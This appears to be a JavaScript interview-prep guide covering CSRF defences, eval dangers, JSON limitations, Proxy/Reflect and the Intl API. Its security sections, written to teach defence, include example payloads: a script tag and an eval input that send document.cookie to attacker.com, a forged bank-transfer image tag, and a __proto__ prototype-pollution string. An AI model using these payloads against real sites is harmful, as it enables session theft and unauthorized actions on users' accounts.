Prevents sending cookies with cross-site requests.

```
Set-Cookie: session=abc; SameSite=Strict; Secure
```

* **Strict:** Never send cross-site
* **Lax:** Allows GET navigation
* **None:** Allows all (must be Secure)

---

#### **3. Require Re-authentication for Critical Actions**

Example: entering password before transfer.

---

#### **4. Double Submit Cookie Pattern**

Send token in both **cookie** and **request body**, compare them.

---

#### **5. Verify `Origin` or `Referer` Headers**

Server checks that the request comes from your domain.

---

### **CSRF vs XSS**

| Feature                     | XSS                                     | CSRF                               |
| --------------------------- | --------------------------------------- | ---------------------------------- |
| **Target**                  | User’s browser executes attacker’s code | Server performs attacker’s action  |
| **Focus**                   | Inject malicious script                 | Exploit existing authentication    |
| **Needs Script Injection?** | Yes                                     | No                                 |
| **Root Cause**              | Input not sanitized                     | Missing token or same-site control |
| **Goal**                    | Steal data                              | Trigger unwanted requests          |

---

## **4. Eval and Dynamic Code Execution Dangers**

### **Definition**

`eval()` executes any string as JavaScript code.
It’s **inherently unsafe**, especially when handling user input.

> “Using eval() is like handing a loaded gun to user input.”

---

### **Example**

```js
const userCode = "alert('Hacked!')";
eval(userCode);
```

If input is:

```js
"fetch('https://attacker.com/steal?cookie=' + document.cookie)"
```

→ Sensitive data exfiltrated.

---

### **Why Eval Is Dangerous**

| Risk                         | Description                                          |
| ---------------------------- | ---------------------------------------------------- |
| **Arbitrary Code Execution** | Executes any JS code, including malicious payloads   |
| **Performance**              | Disables JS engine optimizations (deoptimizes scope) |
| **Security**                 | Enables remote code injection (RCE)                  |
| **Debugging**                | Hard to trace and maintain                           |
| **CSP Violation**            | Inline code blocked by security policies             |

---

### **Eval Alternatives**

| Use Case              | Safer Alternative                                          |
| --------------------- | ---------------------------------------------------------- |
| JSON parsing          | `JSON.parse()`                                             |
| Template evaluation   | `Function` constructor (still unsafe) or templating engine |
| Expression evaluation | Custom parser or sandboxed interpreter                     |
| Dynamic imports       | `import()` with module isolation                           |

---

### **Unsafe Variants**

* `setTimeout("code")`
* `setInterval("code")`
* `new Function("return " + userInput)`
  All of these execute strings as code → unsafe.

---

### **Secure Example (Incorrect vs Correct)**

**Unsafe:**

```js
setTimeout("deleteUser(" + id + ")", 1000);
```

**Safe:**

```js
setTimeout(() => deleteUser(id), 1000);
```

---

### **When Eval Might Be Needed**

* Custom DSL interpreters (in sandboxed environments)
* Trusted internal tools (never public)
* Static analysis or code generation (offline only)

---

## **5. Combined Attacks**

Attackers often chain vulnerabilities.

### **Example: XSS + CSRF**

1. Inject XSS to steal CSRF token.
2. Use stolen token to perform CSRF attack.
3. Gain full control of account.

This is why **defense in depth** is mandatory — not one fix, but multiple layers.

---

## **6. Security Best Practices**

| Category                | Best Practice                            |
| ----------------------- | ---------------------------------------- |
| **Input Handling**      | Always sanitize & validate input         |
| **Output Handling**     | Escape data before rendering in HTML     |
| **Cookies**             | Use HttpOnly, Secure, SameSite           |
| **API Calls**           | Require CSRF tokens                      |
| **CSP**                 | Implement strict Content Security Policy |
| **Eval / Dynamic Code** | Avoid entirely                           |
| **User-Generated HTML** | Sanitize with libraries like DOMPurify   |
| **Authentication**      | Rotate tokens, enforce HTTPS             |
| **Dependency Security** | Use tools like `npm audit`, `snyk`       |

---

## **7. Rapid Fire Interview Questions**

### **XSS**

1. What is XSS?
2. Difference between stored, reflected, and DOM-based XSS?
3. How to prevent XSS in React?
4. What is CSP?
5. Why is `dangerouslySetInnerHTML` dangerous?
6. How can an attacker use XSS to steal cookies?
7. How does DOMPurify help?
8. Can escaping input completely prevent XSS?

---

### **CSRF**

1. Define CSRF in one line.
2. How does CSRF differ from XSS?
3. What is a CSRF token?
4. What does SameSite cookie do?
5. Explain double-submit cookie pattern.
6. Why does CSRF rely on authenticated sessions?
7. How to detect CSRF in network logs?
8. What is origin header validation?

---

### **Eval**

1. What is eval()?
2. Why is eval() dangerous?
3. What happens if you pass user input to eval()?
4. Which alternatives can replace eval()?
5. Does eval affect JS performance?
6. What’s the difference between eval() and Function()?
7. How does CSP handle eval()?
8. Why are setTimeout with strings insecure?

---

## **8. Real-World Examples**

### **XSS in Comment Box**

```html
<script>fetch('https://attacker.com?cookie=' + document.cookie)</script>
```

### **CSRF in Image Tag**

```html
<img src="https://bank.com/transfer?to=hacker&amount=10000">
```

### **Eval Injection**

```js
eval("alert('Hacked')");
```

---

## **9. Summary Comparison Table**

| Aspect            | XSS                | CSRF                        | Eval                      |
| ----------------- | ------------------ | --------------------------- | ------------------------- |
| **Attack Vector** | Injected Script    | Forged Request              | Dynamic Code              |
| **Target**        | Browser/User       | Server/Session              | Application               |
| **Primary Fix**   | Input Sanitization | CSRF Token / SameSite       | Avoid Usage               |
| **Goal**          | Execute code       | Perform unauthorized action | Execute arbitrary code    |
| **Severity**      | High               | High                        | Critical                  |
| **Common in**     | HTML Injection     | Authenticated apps          | Poorly written eval logic |

---

## **10. Visual Model**

```
[XSS]
Attacker → Injects Script → Browser Executes → Data Leaked

[CSRF]
Attacker → Forge Request → Server Trusts Cookie → Action Executed

[Eval]
App → Executes Untrusted String → Full Control to Attacker
```

---

## **11. Final Concept Recap**

| Concept          | Meaning                                       | Prevention                        |
| ---------------- | --------------------------------------------- | --------------------------------- |
| **XSS**          | Malicious script injection into webpage       | Sanitize, escape, CSP             |
| **CSRF**         | Unauthorized request using user’s credentials | Tokens, SameSite cookies          |
| **Eval Dangers** | Executing untrusted code                      | Avoid eval, use safe alternatives |

---

# **JavaScript: JSON Limitations (Full Deep Dive)**

---

## **1. Core Concept Recap**

**JSON (JavaScript Object Notation)**
is a **text-based data format** used for data serialization — converting objects into strings for transmission or storage.

```js
const json = JSON.stringify({ name: "Arjuna", age: 27 });
```

It’s language-independent, lightweight, and universally supported — but **not a perfect clone of JavaScript’s object system**.
There are **strict limitations** in how it represents data and what types are allowed.

---

## **2. Supported Data Types**

| JSON Type | JavaScript Equivalent | Example         |
| --------- | --------------------- | --------------- |
| Object    | Plain Object (`{}`)   | `{"x":1}`       |
| Array     | Array (`[]`)          | `[1, 2, 3]`     |
| String    | String                | `"Hello"`       |
| Number    | Number                | `42`, `3.14`    |
| Boolean   | Boolean               | `true`, `false` |
| Null      | `null`                | `null`          |

Everything else is either **dropped**, **converted**, or **throws**.

---

## **3. Unsupported / Lost Data Types**

| JS Type                        | Behavior in JSON.stringify()                   | Example                                                 |
| ------------------------------ | ---------------------------------------------- | ------------------------------------------------------- |
| `undefined`                    | Omitted (object) / converted to `null` (array) | `{a:undefined}` → `{}`                                  |
| `function`                     | Omitted                                        | `{fn:()=>{}}` → `{}`                                    |
| `Symbol`                       | Omitted                                        | `{x:Symbol()}` → `{}`                                   |
| `NaN`, `Infinity`, `-Infinity` | Converted to `null`                            | `[NaN, Infinity]` → `[null, null]`                      |
| `BigInt`                       | Throws `TypeError`                             | `JSON.stringify(10n)` ❌                                 |
| `Map` / `Set`                  | Becomes `{}`                                   | `new Map()` → `{}`                                      |
| `Date`                         | Converted to ISO string                        | `new Date("2025-12-02")` → `"2025-12-02T00:00:00.000Z"` |
| `RegExp`                       | Converted to `{}`                              | `/abc/` → `{}`                                          |
| `undefined` in arrays          | Converts to `null`                             | `[1, undefined, 3]` → `[1, null, 3]`                    |
| Class instances                | Lose prototype/methods                         | `new Person("A")` → `{}`                                |
| Circular references            | Throws `TypeError`                             | `{ a: {} }; obj.a = obj;` ❌                             |
| Typed Arrays, Buffers          | Lose binary data                               | `new Uint8Array([1,2])` → `{}`                          |

---

## **4. Example: What Actually Happens**

```js
const obj = {
  name: "Questivox",
  score: NaN,
  data: undefined,
  created: new Date(),
  fn: () => "hi",
  info: { a: 1 },
};

console.log(JSON.stringify(obj, null, 2));
```

**Output:**

```json
{
  "name": "Questivox",
  "score": null,
  "created": "2025-12-02T00:00:00.000Z",
  "info": { "a": 1 }
}
```

### Lost:

* `data` (undefined)
* `fn` (function)
* `NaN` converted to `null`
* Date converted to string (not preserved as Date)

---

## **5. Limitation: No Circular References**

JSON cannot represent recursive structures.

```js
const a = {};
a.self = a;
JSON.stringify(a); // ❌ TypeError: Converting circular structure to JSON
```

**Fix:**
Use libraries like `flatted`, `circular-json`, or handle manually with replacers.

---

## **6. Limitation: No Prototype or Class Support**

All JSON objects become **plain objects** when parsed.

```js
class User {
  constructor(name) { this.name = name; }
  greet() { return `Hi ${this.name}`; }
}

const u1 = new User("Arjuna");
const json = JSON.stringify(u1);
const u2 = JSON.parse(json);

console.log(u2.greet); // ❌ undefined (method lost)
```

To restore methods, you must **rehydrate**:

```js
Object.setPrototypeOf(u2, User.prototype);
u2.greet(); // ✅ Works again
```

---

## **7. Limitation: No Custom Properties or Descriptors**

JSON ignores:

* Getters/setters
* Non-enumerable props
* Symbols
* Property descriptors (`configurable`, `writable`, etc.)

```js
const obj = {};
Object.defineProperty(obj, "x", { value: 42, enumerable: false });
console.log(JSON.stringify(obj)); // {}
```

---

## **8. Limitation: Data Precision**

### **Number Range**

JSON supports only IEEE 754 double precision floats.

| Range       | Behavior        |
| ----------- | --------------- |
| ±(2^53 - 1) | Safe            |
| Beyond      | Loses precision |

```js
const n = 999999999999999999999;
JSON.stringify(n); // "1000000000000000000000"
```

### **No BigInt**

```js
JSON.stringify(123n); // ❌ TypeError: Do not know how to serialize a BigInt
```

---

## **9. Limitation: Key Must Be String**

Keys are **always converted to strings** in JSON.

```js
JSON.stringify({ 1: "one", true: "yes", [Symbol()]: "sym" });
// {"1":"one","true":"yes"}
```

* Symbols dropped
* Numbers/booleans → string keys

---

## **10. Limitation: Comments Not Allowed**

JSON strictly disallows comments.

❌ Invalid:

```json
{
  // comment
  "key": "value"
}
```

✅ If you need comments → use **JSON5**, **HJSON**, or custom parser.

---

## **11. Limitation: Limited Date & Time Support**

Dates become strings. When parsed, you get plain strings, not `Date` objects.

```js
const obj = { d: new Date() };
const json = JSON.stringify(obj);
JSON.parse(json).d instanceof Date; // false
```

Need to **revive** manually:

```js
const revived = JSON.parse(json, (key, val) =>
  /^\d{4}-\d{2}-\d{2}T/.test(val) ? new Date(val) : val
);
```

---

## **12. Limitation: Loses Object Identity (Shared References)**

Multiple references to same object become independent clones.

```js
const shared = { count: 1 };
const data = { a: shared, b: shared };

const clone = JSON.parse(JSON.stringify(data));
console.log(clone.a === clone.b); // false ❌
```

---

## **13. Limitation: No `NaN`, `Infinity`, `-Infinity`**

All become `null`.

```js
JSON.stringify([NaN, Infinity, -Infinity]);
// "[null,null,null]"
```

If you need these values, replace manually:

```js
const safe = JSON.stringify(obj, (k, v) =>
  typeof v === "number" && !isFinite(v) ? "∞" : v
);
```

---

## **14. Limitation: Security Risk — Prototype Pollution**

When parsing untrusted JSON, if the data contains `__proto__` or `constructor`,
it can override base object properties when assigned.

```js
const payload = '{"__proto__":{"polluted":true}}';
const data = JSON.parse(payload);
console.log({}.polluted); // true ❌
```

**Mitigation:**
Use safe parse libraries (like `secure-json-parse`) or create object with null prototype.

```js
JSON.parse(payload, (k, v) =>
  k === "__proto__" || k === "constructor" ? undefined : v
);
```

---

## **15. Limitation: No Binary Data**

JSON can’t represent binary — only text.
Base64 encoding is required for byte data.

```js
const bytes = new Uint8Array([72, 73]);
const encoded = btoa(String.fromCharCode(...bytes)); // "SEk="
```

To reconstruct:

```js
const decoded = Uint8Array.from(atob(encoded), c => c.charCodeAt(0));
```

---

## **16. Limitation: Performance for Large Data**

JSON.stringify on huge structures:

* Blocks main thread
* No streaming (synchronous)
* Memory-heavy (creates full string in memory)

**Better approaches:**

* Stream JSON via `JSONStream`
* Use binary formats: **MessagePack**, **CBOR**, **BSON**, **Avro**

---

## **17. Limitation: Loss of Inheritance / Circular Identity**

All class hierarchy, prototype chain, and relationships are stripped:

* Derived classes collapse to plain `{}`.
* Methods lost.
* Shared references broken.

---

## **18. JSON.stringify() Behavior Summary**

| Case                  | Result      |
| --------------------- | ----------- |
| Circular structure    | ❌ TypeError |
| `undefined` in array  | `null`      |
| `undefined` in object | Removed     |
| Function / Symbol     | Removed     |
| `BigInt`              | ❌ TypeError |
| `NaN`, `Infinity`     | `null`      |
| `Date`                | ISO string  |
| Non-enumerables       | Ignored     |
| Sparse arrays         | Keep holes  |
| Custom prototype      | Lost        |

---

## **19. JSON.parse() Limitations**

| Limitation                | Description                       |
| ------------------------- | --------------------------------- |
| No function revival       | Cannot revive constructors        |
| No validation             | Malformed JSON throws SyntaxError |
| No streaming              | Entire string parsed at once      |
| No reviver type awareness | Must manually detect types        |
| Prototype pollution risk  | `__proto__` key injection         |

---

## **20. Safer / Better Alternatives**

| Need               | Alternative                                    |
| ------------------ | ---------------------------------------------- |
| Comments           | **JSON5**, **HJSON**                           |
| Rich data types    | **YAML**, **BSON**, **MessagePack**, **CBOR**  |
| Fast serialization | **structuredClone()** (JS only)                |
| Stream support     | **NDJSON**, **JSONStream**, **Jackson (Java)** |
| Type preservation  | **SuperJSON**, **Zod schemas**                 |

---

## **21. Rapid Fire Interview Questions**

### **Basics**

1. What’s the main purpose of JSON?
2. Which data types does JSON support?
3. Does JSON support `undefined`?
4. Can JSON store a function?
5. How does JSON handle `Date`?

---

### **Intermediate**

6. What happens with circular references in JSON.stringify()?
7. What happens with `NaN` or `Infinity`?
8. How do you revive Dates when parsing JSON?
9. Why are class methods lost in JSON serialization?
10. Why can’t JSON handle BigInt?

---

### **Advanced**

11. How does JSON cause prototype pollution?
12. Why does JSON.stringify([undefined]) → `[null]`?
13. How to serialize `Map` and `Set` to JSON properly?
14. What’s the performance issue with JSON.stringify on large objects?
15. How to store binary data using JSON?

---

## **22. Comparison Table: JSON vs structuredClone**

| Feature              | JSON   | structuredClone |
| -------------------- | ------ | --------------- |
| Supports functions   | ❌      | ❌               |
| Supports `Map`/`Set` | ❌      | ✅               |
| Supports cycles      | ❌      | ✅               |
| Preserves types      | ❌      | ✅               |
| Performance          | Medium | High            |
| Output format        | String | Object          |
| Prototype            | Lost   | Lost            |
| Built-in in browser  | ✅      | ✅ (modern only) |
| Binary transferable  | ❌      | ✅               |

---

## **23. Summary Diagram**

```
      JSON.stringify(obj)
             ↓
   [Serializable Only]
             ↓
   {
     objects,
     arrays,
     strings,
     numbers,
     booleans,
     null
   }
             ↓
      → Text JSON String
             ↓
      JSON.parse(json)
             ↓
     Plain Object (no class, no funcs)
```

---

## **24. Key Takeaway**

**JSON is not a full JavaScript object serializer — it’s a structured, limited data interchange format.**

✅ Great for:

* APIs
* Config files
* Data storage

❌ Not for:

* Complex objects
* Classes, functions, symbols, cycles
* Binary or high-precision numeric data

If you need **complete data preservation**, use:

* `structuredClone()`
* Binary formats (MessagePack/CBOR)
* Specialized libraries (SuperJSON, Flatted)

---

**One-liner:**

> JSON is a *safe but dumb* data format — it keeps data, not behavior.


# **JavaScript: Proxies & Reflect API (Deep Breakdown, No Fluff)**

---

## **1. Core Concept**

### **Proxy**

A **Proxy** in JavaScript is an object that **wraps another object (target)** and allows you to **intercept and redefine its fundamental operations** — like property access, assignment, enumeration, or function calls.

> **In short:** A proxy = “middleware” between code and object.

```js
const proxy = new Proxy(target, handler);
```

### **Reflect**

The **Reflect API** is a built-in object providing **methods that mirror the default object operations** (like `get`, `set`, `apply`, etc.), letting you call them explicitly inside Proxy traps or standalone.

> **In short:** `Reflect` = standardized way to do what JS normally does internally.

---

## **2. Why They Exist**

| Problem                                                   | Solution            |
| --------------------------------------------------------- | ------------------- |
| Want to observe or modify how properties are read/written | **Proxy traps**     |
| Want consistent, functional-style object operations       | **Reflect methods** |
| Need to build reactivity (like Vue.js, MobX)              | Proxies             |
| Need meta-programming or validation layer                 | Proxies + Reflect   |

---

## **3. Basic Proxy Syntax**

```js
const proxy = new Proxy(target, handler);
```

* **`target`** → the original object
* **`handler`** → an object with trap functions that intercept operations

If a trap is not defined, it falls back to the default behavior (handled automatically).

---

## **4. Common Proxy Traps**

| Trap                                     | Intercepts                   | Typical Use                 |
| ---------------------------------------- | ---------------------------- | --------------------------- |
| `get(target, prop, receiver)`            | Property read (`obj.prop`)   | Logging, computed values    |
| `set(target, prop, value, receiver)`     | Property write               | Validation, reactivity      |
| `has(target, prop)`                      | `prop in obj`                | Hiding private fields       |
| `deleteProperty(target, prop)`           | `delete obj[prop]`           | Protect immutability        |
| `ownKeys(target)`                        | `Object.keys()` / `for...in` | Filter properties           |
| `getOwnPropertyDescriptor(target, prop)` | Metadata read                | Hide descriptors            |
| `defineProperty(target, prop, desc)`     | `Object.defineProperty()`    | Validation on descriptors   |
| `getPrototypeOf(target)`                 | `Object.getPrototypeOf()`    | Virtual prototypes          |
| `setPrototypeOf(target, proto)`          | Prototype changes            | Restrict inheritance        |
| `isExtensible(target)`                   | `Object.isExtensible()`      | Lock object extension       |
| `preventExtensions(target)`              | `Object.preventExtensions()` | Protect structure           |
| `apply(target, thisArg, args)`           | Function call (`fn()`)       | Logging, argument control   |
| `construct(target, args, newTarget)`     | `new target()`               | Class instantiation control |

---

## **5. Simple Example — Logging Property Access**

```js
const user = { name: "Arjuna", age: 27 };

const proxy = new Proxy(user, {
  get(target, prop) {
    console.log(`Accessed: ${prop}`);
    return target[prop];
  }
});

proxy.name; // Accessed: name
```

---

## **6. Example — Validation Layer**

```js
const person = {};

const proxy = new Proxy(person, {
  set(target, prop, value) {
    if (prop === "age" && typeof value !== "number") {
      throw new TypeError("Age must be a number");
    }
    target[prop] = value;
    return true;
  }
});

proxy.age = 27;     // ✅ OK
proxy.age = "young"; // ❌ TypeError
```

---

## **7. Example — Protecting Properties**

```js
const obj = { secret: 123, visible: true };

const proxy = new Proxy(obj, {
  has(target, prop) {
    if (prop === "secret") return false;
    return prop in target;
  }
});

console.log("secret" in proxy); // false
console.log("visible" in proxy); // true
```

---

## **8. Example — Hiding Internal Fields**

```js
const data = { _private: 100, value: 42 };

const proxy = new Proxy(data, {
  ownKeys(target) {
    return Reflect.ownKeys(target).filter(k => !k.startsWith("_"));
  }
});

console.log(Object.keys(proxy)); // ["value"]
```

---

## **9. Example — Auto Default Values**

```js
const defaults = new Proxy({}, {
  get(target, prop) {
    if (!(prop in target)) target[prop] = 0;
    return target[prop];
  }
});

console.log(defaults.count); // 0 (auto-created)
defaults.count += 5;
console.log(defaults.count); // 5
```

---

## **10. Example — Function Proxies**

```js
function sum(a, b) { return a + b; }

const logged = new Proxy(sum, {
  apply(target, thisArg, args) {
    console.log(`Called with ${args}`);
    return Reflect.apply(target, thisArg, args);
  }
});

logged(5, 6); // "Called with 5,6"
```

---

## **11. Example — Class Constructor Trap**

```js
class User { constructor(name) { this.name = name; } }

const ProxyUser = new Proxy(User, {
  construct(target, args) {
    console.log(`Creating instance with args: ${args}`);
    return Reflect.construct(target, args);
  }
});

const u = new ProxyUser("Arjuna");
// Creating instance with args: Arjuna
```

---

## **12. The Reflect API (Essentials)**

Reflect provides static methods for all basic operations that Proxies intercept.

| Method                                        | Equivalent to                                                     | Description             |
| --------------------------------------------- | ----------------------------------------------------------------- | ----------------------- |
| `Reflect.get(obj, prop, receiver)`            | `obj[prop]`                                                       | Read a property         |
| `Reflect.set(obj, prop, val, receiver)`       | `obj[prop] = val`                                                 | Assign a property       |
| `Reflect.has(obj, prop)`                      | `prop in obj`                                                     | Check existence         |
| `Reflect.deleteProperty(obj, prop)`           | `delete obj[prop]`                                                | Delete property         |
| `Reflect.ownKeys(obj)`                        | `Object.getOwnPropertyNames()` + `Object.getOwnPropertySymbols()` | List all keys           |
| `Reflect.defineProperty(obj, prop, desc)`     | `Object.defineProperty()`                                         | Define property         |
| `Reflect.getOwnPropertyDescriptor(obj, prop)` | `Object.getOwnPropertyDescriptor()`                               | Get property descriptor |
| `Reflect.isExtensible(obj)`                   | `Object.isExtensible()`                                           | Check if extensible     |
| `Reflect.preventExtensions(obj)`              | `Object.preventExtensions()`                                      | Prevent new props       |
| `Reflect.getPrototypeOf(obj)`                 | `Object.getPrototypeOf()`                                         | Get prototype           |
| `Reflect.setPrototypeOf(obj, proto)`          | `Object.setPrototypeOf()`                                         | Set prototype           |
| `Reflect.apply(fn, thisArg, args)`            | `fn.apply(thisArg, args)`                                         | Call function safely    |
| `Reflect.construct(Target, args, NewTarget)`  | `new Target(...args)`                                             | Instantiate class       |

---

## **13. Example — Using Reflect inside Proxy**

Best practice: **use Reflect** inside traps to preserve default behavior.

```js
const user = { name: "Arjuna" };

const proxy = new Proxy(user, {
  get(target, prop, receiver) {
    console.log("GET", prop);
    return Reflect.get(target, prop, receiver);
  },
  set(target, prop, value, receiver) {
    console.log("SET", prop, value);
    return Reflect.set(target, prop, value, receiver);
  }
});

proxy.name;      // Logs GET name
proxy.age = 28;  // Logs SET age 28
```

---

## **14. Reflect vs Object Differences**

| Operation       | `Object`                  | `Reflect`                   | Difference                                 |
| --------------- | ------------------------- | --------------------------- | ------------------------------------------ |
| Define property | Throws on failure         | Returns `true/false`        | Reflect is safer                           |
| Delete property | N/A                       | Returns boolean             | Reflect.deleteProperty(obj, key) → boolean |
| Prototype set   | Silent fail on sealed obj | Returns boolean             | Reflect gives feedback                     |
| Apply function  | Needs `.apply()`          | Built-in method             | Reflect more readable                      |
| Return type     | Varies                    | Consistent boolean or value | Reflect uniform design                     |

---

## **15. Example — Validation with Reflect**

```js
const product = {};

const proxy = new Proxy(product, {
  set(target, prop, value) {
    if (prop === "price" && value < 0) return false;
    return Reflect.set(target, prop, value);
  }
});

proxy.price = 50; // ✅
proxy.price = -5; // ❌ ignored (returns false silently)
```

---

## **16. Example — Reactive System (Simplified Vue-Like)**

```js
function reactive(obj) {
  return new Proxy(obj, {
    get(target, prop) {
      console.log(`Reading ${prop}`);
      return Reflect.get(target, prop);
    },
    set(target, prop, value) {
      console.log(`Setting ${prop} to ${value}`);
      return Reflect.set(target, prop, value);
    }
  });
}

const state = reactive({ count: 0 });
state.count++; // Reading count / Setting count to 1
```

This mechanism is how **Vue 3’s reactivity system** works under the hood.

---

## **17. Example — Default Fallback Using Reflect**

```js
const safe = new Proxy({}, {
  get(target, prop) {
    return Reflect.get(target, prop) ?? `Property "${prop}" not found`;
  }
});

console.log(safe.name); // "Property "name" not found"
```

---

## **18. Combining Proxies with Reflect for Safe Inheritance**

```js
class Account {
  constructor(balance) { this.balance = balance; }
  withdraw(amount) { this.balance -= amount; }
}

const LoggedAccount = new Proxy(Account, {
  construct(target, args, newTarget) {
    console.log("Creating new account");
    return Reflect.construct(target, args, newTarget);
  }
});

new LoggedAccount(500);
```

---

## **19. Proxy Limitations**

| Limitation                          | Description                                    |
| ----------------------------------- | ---------------------------------------------- |
| Performance                         | Slightly slower than direct access             |
| No proxy on primitive values        | Must wrap objects                              |
| Breaking equality                   | `proxy !== target`                             |
| JSON.stringify may skip proxy traps | Doesn’t call `get` trap                        |
| Hard to clone                       | `structuredClone(proxy)` loses traps           |
| Can’t proxy non-extensible targets  | Must be extensible unless frozen intentionally |

---

## **20. Use Cases in Real Apps**

| Use Case                | Example                           |
| ----------------------- | --------------------------------- |
| **Data Validation**     | Check assignments                 |
| **Access Control**      | Hide private props (`_secret`)    |
| **Logging & Debugging** | Track property access             |
| **Lazy Initialization** | Initialize values on demand       |
| **Virtual Collections** | On-demand data (e.g., pagination) |
| **Security Wrappers**   | Sandbox untrusted code            |
| **Reactivity System**   | Vue 3, MobX, Svelte internals     |

---

## **21. Rapid Fire Interview Questions**

### **Basics**

1. What does a Proxy do in JavaScript?
2. What are “traps” in Proxy?
3. What’s the syntax for creating a Proxy?
4. Does a Proxy modify the original object?
5. What’s the purpose of `Reflect`?

---

### **Intermediate**

6. What’s the difference between `Object.defineProperty` and Proxy?
7. What’s the role of `Reflect.get()` inside a Proxy handler?
8. How does `apply` trap differ from `construct` trap?
9. Can Proxy intercept `Object.keys()`?
10. What happens if you access a non-existent property in Proxy?

---

### **Advanced**

11. How is Proxy used for reactivity (Vue 3)?
12. Why is `Reflect` considered safer than `Object` methods?
13. How do you handle nested Proxies?
14. What’s the impact of Proxy on performance?
15. Can Proxy handle symbols and private fields?

---

## **22. Practical Example — Logging All Object Operations**

```js
const monitor = new Proxy({}, {
  get(target, prop) {
    console.log(`GET ${prop}`);
    return Reflect.get(target, prop);
  },
  set(target, prop, value) {
    console.log(`SET ${prop} = ${value}`);
    return Reflect.set(target, prop, value);
  },
  deleteProperty(target, prop) {
    console.log(`DELETE ${prop}`);
    return Reflect.deleteProperty(target, prop);
  }
});

monitor.a = 10;  // SET a = 10
monitor.a;       // GET a
delete monitor.a;// DELETE a
```

---

## **23. Summary Table — Proxy vs Reflect**

| Feature        | **Proxy**                        | **Reflect**                |
| -------------- | -------------------------------- | -------------------------- |
| Type           | Wrapper object                   | Static utility             |
| Purpose        | Intercept / redefine operations  | Perform default behavior   |
| Customization  | Yes (define traps)               | No (just executes default) |
| Replaces       | `Object.defineProperty` patterns | Internal methods           |
| Usage          | Reactive, validation, logging    | Inside proxies, meta ops   |
| Return Type    | New proxy object                 | Boolean/value              |
| Safe Execution | No (throws normally)             | Yes (returns boolean)      |

---

## **24. Final Concept Recap**

| Concept           | Meaning                                                              |
| ----------------- | -------------------------------------------------------------------- |
| **Proxy**         | A wrapper intercepting and customizing fundamental object operations |
| **Trap**          | A method that hooks into an operation (get, set, etc.)               |
| **Reflect**       | Provides default behavior for operations that traps override         |
| **Best Practice** | Use `Reflect` inside Proxy traps for predictable behavior            |

---

## **25. One-Line Summary**

> **Proxy intercepts → Reflect executes.**
> Together, they give full control over how JavaScript objects behave internally.


# **JavaScript: Intl API (Internationalization) — Complete Breakdown**

---

## **1. Core Definition**

The **`Intl` API** (Internationalization API) provides built-in objects and methods in JavaScript for **locale-sensitive** formatting and comparison — handling **numbers, dates, times, currencies, lists, plurals, and more**, according to language and regional conventions.

> **Purpose:**
> To format data (dates, numbers, strings) correctly across locales — without manually coding every language rule.

---

## **2. Why Intl Exists**

Before `Intl`, developers hardcoded date and number formats — error-prone and non-globalized.

```js
// ❌ Manual formatting (old way)
const date = new Date();
console.log(`${date.getDate()}/${date.getMonth() + 1}/${date.getFullYear()}`); // 2/12/2025
```

→ Fails for users expecting `12/2/2025`, `2025年12月2日`, etc.

`Intl` fixes this by **delegating formatting rules to the browser's locale engine**.

---

## **3. Intl Overview (Core Components)**

| Category                   | Object                    | Use                                               |
| -------------------------- | ------------------------- | ------------------------------------------------- |
| **Number Formatting**      | `Intl.NumberFormat`       | Format numbers, currencies, percentages           |
| **Date & Time Formatting** | `Intl.DateTimeFormat`     | Format dates, times, calendars                    |
| **String Comparison**      | `Intl.Collator`           | Locale-sensitive string sorting/comparison        |
| **Plural Rules**           | `Intl.PluralRules`        | Determine plural forms (one, few, many, etc.)     |
| **List Formatting**        | `Intl.ListFormat`         | Join lists with locale rules (“A, B and C”)       |
| **Relative Time**          | `Intl.RelativeTimeFormat` | Format relative time (“3 days ago”, “in 2 hours”) |
| **Display Names**          | `Intl.DisplayNames`       | Localized names of languages, currencies, regions |
| **Segmenter**              | `Intl.Segmenter`          | Text segmentation (graphemes, words, sentences)   |

---

## **4. Locale Identifier Syntax**

Locale string = `"language[-script][-region][-variants]"`

Examples:

```js
"en-US"   // English (United States)
"en-GB"   // English (UK)
"fr-FR"   // French (France)
"hi-IN"   // Hindi (India)
"zh-Hant-TW" // Chinese, Traditional script, Taiwan
```

---

## **5. Intl.NumberFormat**

Used to format numbers according to locale conventions.

### **Basic Usage**

```js
new Intl.NumberFormat('en-US').format(1234567.89);
// "1,234,567.89"

new Intl.NumberFormat('de-DE').format(1234567.89);
// "1.234.567,89"
```

### **Currency**

```js
new Intl.NumberFormat('en-IN', {
  style: 'currency',
  currency: 'INR'
}).format(25000);

// "₹25,000.00"
```

### **Percent**

```js
new Intl.NumberFormat('en-US', {
  style: 'percent',
  minimumFractionDigits: 2
}).format(0.756);

// "75.60%"
```

### **Scientific / Compact**

```js
new Intl.NumberFormat('en', { notation: 'scientific' }).format(98765);
// "9.877E4"

new Intl.NumberFormat('en', { notation: 'compact' }).format(1500);
// "1.5K"
```

---

## **6. Intl.DateTimeFormat**

Formats date and time according to locale and options.

### **Basic**

```js
new Intl.DateTimeFormat('en-US').format(new Date());
// "12/2/2025"

new Intl.DateTimeFormat('fr-FR').format(new Date());
// "02/12/2025"
```

### **Detailed Options**

```js
const fmt = new Intl.DateTimeFormat('en-IN', {
  weekday: 'long',
  year: 'numeric',
  month: 'long',
  day: 'numeric',
  hour: '2-digit',
  minute: '2-digit',
  timeZoneName: 'short'
});

fmt.format(new Date());
// "Tuesday, 2 December 2025 at 03:30 pm IST"
```

### **Time Zones**

```js
new Intl.DateTimeFormat('en-US', { timeZone: 'Asia/Tokyo' }).format(new Date());
// "12/2/2025"
```

---

## **7. Intl.Collator**

For locale-sensitive **string comparison and sorting**.

```js
const collator = new Intl.Collator('de', { sensitivity: 'base' });
["z", "ä", "a"].sort(collator.compare);
// ["a", "ä", "z"]
```

### **Comparison Example**

```js
new Intl.Collator('en').compare('a', 'A'); // 0 (case-insensitive by default)
new Intl.Collator('en', { sensitivity: 'case' }).compare('a', 'A'); // -1
```

---

## **8. Intl.PluralRules**

Determines which plural rule a number falls under (e.g., “one”, “few”, “many”).

```js
const plural = new Intl.PluralRules('en-US');
plural.select(1); // "one"
plural.select(3); // "other"

const ar = new Intl.PluralRules('ar');
ar.select(0); // "zero"
ar.select(2); // "two"
```

### **Example:**

```js
const rules = new Intl.PluralRules('fr');
const messages = { one: "1 article", other: "# articles" };
const count = 5;
messages[rules.select(count)].replace("#", count);
// "5 articles"
```

---

## **9. Intl.ListFormat**

Formats lists in a human-friendly, locale-correct way.

```js
new Intl.ListFormat('en', { style: 'long', type: 'conjunction' })
  .format(['Apples', 'Bananas', 'Cherries']);
// "Apples, Bananas, and Cherries"

new Intl.ListFormat('es', { style: 'short', type: 'disjunction' })
  .format(['A', 'B', 'C']);
// "A, B o C"
```

---

